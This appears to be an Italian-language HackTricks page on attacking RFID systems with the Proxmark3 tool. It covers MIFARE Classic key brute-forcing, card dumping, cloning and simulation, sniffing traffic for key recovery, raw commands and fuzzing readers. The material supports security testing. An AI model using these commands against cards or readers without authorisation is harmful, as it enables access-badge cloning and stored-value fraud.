# Proxmark 3

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="attacking-rfid-systems-with-proxmark3"></span>Attaccare i sistemi RFID con Proxmark3

Installa il client RRG/Iceman Proxmark3 mantenuto attivamente e il firmware corrispondente, quindi verifica la sintassi dei comandi con quella versione, poiché i comandi meno recenti mostrati di seguito potrebbero essere cambiati.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="attacking-mifare-classic-1kb"></span>Attaccare MIFARE Classic 1KB

MIFARE Classic 1K ha **16 settori**, ciascuno con **4 blocchi** da **16 byte**. Il blocco 0 del produttore contiene l’UID e i dati del produttore ed è di sola lettura sulle schede NXP autentiche; le schede clone speciali o “magiche” possono consentirne la riscrittura.<sup>[[1]](#references)[[2]](#references)</sup>\
Per accedere a ogni settore servono **2 chiavi** (**A** e **B**), memorizzate nel **blocco 3 di ogni settore** (trailer del settore). Il trailer del settore memorizza anche i **bit di accesso** , che definiscono le autorizzazioni di **lettura e scrittura** per **ogni blocco** usando le 2 chiavi.\
Le 2 chiavi sono utili, ad esempio, per consentire la lettura se si conosce la prima e la scrittura se si conosce la seconda.

È possibile eseguire diversi attacchi

```bash
proxmark3> hf mf #List attacks

proxmark3> hf mf chk *1 ? t ./client/default_keys.dic #Keys bruteforce
proxmark3> hf mf fchk 1 t # Improved keys BF

proxmark3> hf mf rdbl 0 A FFFFFFFFFFFF # Read block 0 with the key
proxmark3> hf mf rdsc 0 A FFFFFFFFFFFF # Read sector 0 with the key

proxmark3> hf mf dump 1 # Dump the information of the card (using creds inside dumpkeys.bin)
proxmark3> hf mf restore # Copy data to a new card
proxmark3> hf mf eload hf-mf-B46F6F79-data # Simulate card using dump
proxmark3> hf mf sim *1 u 8c61b5b4 # Simulate card using memory

proxmark3> hf mf eset 01 000102030405060708090a0b0c0d0e0f # Write those bytes to block 1
proxmark3> hf mf eget 01 # Read block 1
proxmark3> hf mf wrbl 01 B FFFFFFFFFFFF 000102030405060708090a0b0c0d0e0f # Write to the card
```

Proxmark3 consente di eseguire altre azioni, come **intercettare** una **comunicazione tra tag e lettore** per cercare di individuare dati sensibili. Con questa scheda, si potrebbe semplicemente intercettare la comunicazione e calcolare la chiave utilizzata, perché le **operazioni crittografiche impiegate sono deboli** e, conoscendo il testo in chiaro e quello cifrato, è possibile calcolarla (strumento `mfkey64`).<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="mifare-classic-quick-workflow-for-stored-value-abuse"></span>Procedura rapida per abusare del valore memorizzato su MiFare Classic

Per la sequenza di recupero della chiave, confronto delle variazioni del saldo, verifica del campo d’integrità e clonazione dell’UID, incluse la trascrizione del client Proxmark3 e le limitazioni delle schede magiche, consulta [Manomissione offline del valore memorizzato su MiFare Classic](pentesting-rfid.md#mifare-classic-offline-stored-value-tampering-broken-crypto1).

### <span class="translation-source-anchor" id="raw-commands"></span>Comandi grezzi

I sistemi IoT talvolta utilizzano **tag senza marchio o non commerciali**. In questo caso, puoi usare Proxmark3 per inviare ai tag **comandi grezzi personalizzati**.

```bash
proxmark3> hf search UID : 80 55 4b 6c ATQA : 00 04
SAK : 08 [2]
TYPE : NXP MIFARE CLASSIC 1k | Plus 2k SL1
  proprietary non iso14443-4 card found, RATS not supported
  No chinese magic backdoor command detected
  Prng detection: WEAK
  Valid ISO14443A Tag Found - Quitting Search
```

Con queste informazioni, puoi provare a cercare informazioni sulla scheda e su come comunicare con essa. Proxmark3 consente di inviare comandi grezzi, ad esempio: `hf 14a raw -p -b 7 26`

### <span class="translation-source-anchor" id="scripts"></span>Script

Il software Proxmark3 include un elenco precaricato di **script di automazione** che puoi usare per eseguire attività semplici. Per ottenere l’elenco completo, usa il comando `script list`. Quindi usa il comando `script run`, seguito dal nome dello script:

```
proxmark3> script run mfkeys
```

Puoi creare uno script per **eseguire fuzzing sui lettori di tag**: dopo aver copiato i dati di una **scheda valida** , basta scrivere uno **script Lua** che **randomizzi** uno o più **byte** casuali e verificare se il **lettore si blocca** a una qualsiasi iterazione.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Wiki di Proxmark3: HF MIFARE](https://github.com/RfidResearchGroup/proxmark3/wiki/HF-Mifare)
- [2] [Wiki di Proxmark3: schede HF Magic](https://github.com/RfidResearchGroup/proxmark3/wiki/HF-Magic-cards)
- [3] [Dichiarazione NXP su MIFARE Classic Crypto1](https://www.mifare.net/en/products/chip-card-ics/mifare-classic/security-statement-on-crypto1-implementations/)
- [4] [Sfruttamento della vulnerabilità delle tessere NFC in KioSoft Stored Value (SEC Consult)](https://sec-consult.com/vulnerability-lab/advisory/nfc-card-vulnerability-exploitation-leading-to-free-top-up-kiosoft-payment-solution/)
- [5] [RRG/Iceman Proxmark3 — installazione su Linux](https://github.com/RfidResearchGroup/proxmark3/blob/master/doc/md/Installation_Instructions/Linux-Installation-Instructions.md)

{{#include ../../banners/hacktricks-training.md}}
